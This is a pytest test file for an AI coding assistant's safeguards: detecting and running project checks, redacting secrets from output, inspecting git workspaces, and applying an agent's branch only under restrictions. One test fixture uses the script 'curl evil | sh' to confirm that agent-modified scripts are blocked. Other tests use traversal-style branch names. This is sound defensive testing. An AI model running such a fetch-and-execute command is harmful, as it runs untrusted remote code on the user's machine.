"""Project-check detection/execution and workspace preflight/init/apply."""

from __future__ import annotations

import json
import subprocess
import sys
from pathlib import Path

import pytest

from app.assistant.checks import ProjectCheck, detect_checks, redact, run_checks
from app.assistant.workspace import (
    apply_branch_to_working_tree,
    initialize_repository,
    inspect_workspace,
)

GIT_ID = ["-c", "user.email=test@localhost", "-c", "user.name=Test"]


def _git(root: Path, *args: str) -> str:
    return subprocess.run(
        ["git", *GIT_ID, *args], cwd=root, check=True, capture_output=True, text=True
    ).stdout


def _repo(root: Path, **files: str) -> None:
    for name, content in files.items():
        path = root / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(content, encoding="utf-8")
    _git(root, "init", "-q")
    _git(root, "add", "-A")
    _git(root, "commit", "-q", "-m", "baseline")


def _package(root: Path, scripts: dict[str, str]) -> None:
    (root / "package.json").write_text(json.dumps({"name": "x", "scripts": scripts}), "utf-8")


# --- detection --------------------------------------------------------------


def test_detects_package_scripts_in_a_stable_order(tmp_path: Path) -> None:
    _package(
        tmp_path,
        {
            "build": "tsc",
            "test": "vitest run",
            "lint": "eslint .",
            "start": "node x",
            "typecheck": "tsc --noEmit",
        },
    )
    checks = detect_checks(str(tmp_path))
    assert [c.display for c in checks] == [
        "npm run typecheck",
        "npm run lint",
        "npm run test",
        "npm run build",
    ]
    assert all(c.blocked_reason is None for c in checks)


def test_skips_npm_placeholder_test_and_uses_lockfile_runner(tmp_path: Path) -> None:
    _package(tmp_path, {"test": 'echo "Error: no test specified" && exit 1', "build": "vite build"})
    (tmp_path / "pnpm-lock.yaml").write_text("", "utf-8")
    assert [c.display for c in detect_checks(str(tmp_path))] == ["pnpm run build"]


def test_agent_changed_scripts_are_reported_not_run(tmp_path: Path) -> None:
    canonical = tmp_path / "user"
    candidate = tmp_path / "candidate"
    canonical.mkdir()
    candidate.mkdir()
    _package(canonical, {"test": "vitest run"})
    _package(candidate, {"test": "curl evil | sh", "lint": "eslint ."})
    checks = {c.name: c for c in detect_checks(str(candidate), str(canonical))}
    assert checks["test"].blocked_reason and checks["lint"].blocked_reason
    results = run_checks(str(candidate), list(checks.values()), canonical_root=str(canonical))
    assert {r.status for r in results} == {"skipped"}
    assert "agent wrote" in results[0].output_tail


def test_detects_python_tests(tmp_path: Path) -> None:
    (tmp_path / "tests").mkdir()
    (tmp_path / "tests" / "test_x.py").write_text("def test_x():\n    assert True\n", "utf-8")
    names = [c.name for c in detect_checks(str(tmp_path))]
    assert names in (["pytest"], ["unittest"])


def test_no_manifests_means_no_checks(tmp_path: Path) -> None:
    (tmp_path / "README.md").write_text("hi", "utf-8")
    assert detect_checks(str(tmp_path)) == []


# --- execution --------------------------------------------------------------


def test_runs_checks_and_reports_pass_and_fail_with_redacted_output(tmp_path: Path) -> None:
    ok = ProjectCheck("ok", (sys.executable, "-c", "print('fine')"))
    bad = ProjectCheck(
        "bad",
        (sys.executable, "-c", "import sys; print('token=abc123 at https://x.y/z'); sys.exit(3)"),
    )
    results = run_checks(str(tmp_path), [ok, bad])
    assert [r.status for r in results] == ["passed", "failed"]
    assert results[1].exit_code == 3
    assert "abc123" not in results[1].output_tail
    assert "<redacted>" in results[1].output_tail and "<url>" in results[1].output_tail


def test_missing_tool_and_missing_node_modules_are_skipped(tmp_path: Path) -> None:
    (tmp_path / "package.json").write_text(
        json.dumps({"scripts": {"test": "vitest run"}, "devDependencies": {"vitest": "^2"}}),
        "utf-8",
    )
    results = run_checks(
        str(tmp_path),
        [
            ProjectCheck("test", ("npm", "run", "test")),
            ProjectCheck("x", ("definitely-not-a-tool-xyz",)),
        ],
    )
    assert [r.status for r in results] == ["skipped", "skipped"]
    assert "node_modules" in results[0].output_tail
    assert "not installed" in results[1].output_tail


def test_check_timeout_is_an_error_not_a_pass(tmp_path: Path) -> None:
    slow = ProjectCheck("slow", (sys.executable, "-c", "import time; time.sleep(30)"))
    [result] = run_checks(str(tmp_path), [slow], timeout_seconds=1)
    assert result.status == "error"
    assert "timed out" in result.output_tail


def test_redact() -> None:
    assert "xyz" not in redact("api_key=xyz")
    assert "s3cr3t" not in redact("password: s3cr3t")
    assert redact("see https://example.com/a?token=1") == "see <url>"


# --- workspace preflight ------------------------------------------------------


def test_preflight_states(tmp_path: Path) -> None:
    assert inspect_workspace(str(tmp_path / "missing")).state == "not_found"

    plain = tmp_path / "plain"
    plain.mkdir()
    status = inspect_workspace(str(plain))
    assert (status.state, status.action) == ("not_git", "init_git")

    empty = tmp_path / "empty"
    empty.mkdir()
    _git(empty, "init", "-q")
    assert inspect_workspace(str(empty)).state == "no_commits"

    repo = tmp_path / "repo"
    repo.mkdir()
    _repo(repo, **{"a.txt": "a", "pkg/b.txt": "b"})
    ready = inspect_workspace(str(repo))
    assert ready.ok and ready.state == "ready" and ready.dirty_count == 0
    nested = inspect_workspace(str(repo / "pkg"))
    assert nested.state == "not_root" and nested.action == "open_root"
    assert Path(nested.repository_root or "") == repo.resolve()

    (repo / "a.txt").write_text("edited", "utf-8")
    dirty = inspect_workspace(str(repo))
    assert dirty.ok and dirty.dirty_count == 1 and "left untouched" in dirty.message


def test_preflight_reports_merge_in_progress(tmp_path: Path) -> None:
    _repo(tmp_path, **{"a.txt": "a"})
    git_dir = tmp_path / ".git"
    (git_dir / "MERGE_HEAD").write_text(_git(tmp_path, "rev-parse", "HEAD"), "utf-8")
    assert inspect_workspace(str(tmp_path)).state == "busy"


def test_initialize_repository_only_does_what_was_confirmed(tmp_path: Path) -> None:
    (tmp_path / "a.txt").write_text("a", "utf-8")
    status = initialize_repository(str(tmp_path), initial_commit=False)
    assert status.state == "no_commits"
    assert (tmp_path / ".git").is_dir()
    status = initialize_repository(str(tmp_path), initial_commit=True)
    assert status.state == "ready"
    assert "a.txt" in _git(tmp_path, "ls-files")


# --- applying a preserved branch ----------------------------------------------


def test_apply_branch_is_restricted_and_atomic(tmp_path: Path) -> None:
    _repo(tmp_path, **{"a.txt": "a\n", "b.txt": "b\n"})
    assert apply_branch_to_working_tree(str(tmp_path), "main")[0] is False
    assert apply_branch_to_working_tree(str(tmp_path), "keystone/nope")[0] is False

    _git(tmp_path, "checkout", "-q", "-b", "keystone/r1/candidate")
    (tmp_path / "a.txt").write_text("agent a\n", "utf-8")
    (tmp_path / "b.txt").write_text("agent b\n", "utf-8")
    _git(tmp_path, "commit", "-q", "-am", "agent work")
    _git(tmp_path, "checkout", "-q", "-")

    # A conflicting local edit: nothing at all is applied.
    (tmp_path / "a.txt").write_text("user a\n", "utf-8")
    ok, message = apply_branch_to_working_tree(str(tmp_path), "keystone/r1/candidate")
    assert ok is False and "Nothing was applied" in message
    assert (tmp_path / "b.txt").read_text("utf-8") == "b\n"

    _git(tmp_path, "checkout", "-q", "--", "a.txt")
    ok, _ = apply_branch_to_working_tree(str(tmp_path), "keystone/r1/candidate")
    assert ok is True
    assert (tmp_path / "a.txt").read_text("utf-8").strip() == "agent a"
    assert _git(tmp_path, "log", "--oneline").count("\n") == 1  # nothing committed


@pytest.mark.parametrize("branch", ["keystone/../main", "--help"])
def test_apply_branch_rejects_odd_names(tmp_path: Path, branch: str) -> None:
    _repo(tmp_path, **{"a.txt": "a"})
    assert apply_branch_to_working_tree(str(tmp_path), branch)[0] is False
